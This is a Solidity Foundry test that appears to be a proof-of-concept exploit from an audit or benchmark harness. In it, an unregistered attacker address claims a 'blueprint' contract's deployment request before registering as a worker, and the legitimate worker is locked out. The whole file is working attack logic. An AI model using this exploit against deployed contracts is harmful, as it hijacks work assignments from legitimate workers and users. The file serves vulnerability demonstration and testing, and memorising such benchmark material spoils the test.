// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = workerAddress;
        address attacker = address(0xBEEF);
        address user = address(0xCAFE);

        // Legitimate worker registers before the attack.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // Before attack: a fresh request can be claimed by the legitimate worker.
        bytes32 pid1 = keccak256("proj-before");
        bytes32 req1 = _createRequestAs(user, pid1);
        vm.prank(worker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attacker is unregistered and claims a fresh request.
        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0, "attacker already registered");
        bytes32 pid2 = keccak256("proj-after");
        bytes32 req2 = _createRequestAs(user, pid2);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Attacker registers after claiming; the earlier assignment persists.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"5678");
        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker assignment not persisted");

        // After attack: legitimate worker cannot claim the fresh request.
        vm.prank(worker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit worker claimed attacker-picked request");
    }

    function _createRequestAs(address user, bytes32 pid) private returns (bytes32 req) {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }
}
